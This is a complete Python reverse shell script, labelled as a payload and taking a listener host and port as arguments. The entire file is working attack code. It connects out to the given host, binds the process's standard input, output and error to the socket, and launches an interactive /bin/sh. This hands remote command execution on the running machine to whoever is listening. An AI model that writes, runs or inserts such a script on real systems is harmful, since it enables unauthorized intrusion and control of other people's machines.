#!/usr/bin/env python3
"""
Python Reverse Shell Payload
Usage: python3 reverse_shell.py <LHOST> <LPORT>
Risk: CRITICAL - Provides interactive shell access
"""

import socket
import subprocess
import os
import sys

def reverse_shell(host, port):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, int(port)))
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        os.dup2(s.fileno(), 2)
        subprocess.call(["/bin/sh", "-i"])
    except Exception as e:
        print(f"Connection failed: {e}")

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python3 reverse_shell.py <LHOST> <LPORT>")
        sys.exit(1)
    
    reverse_shell(sys.argv[1], sys.argv[2])
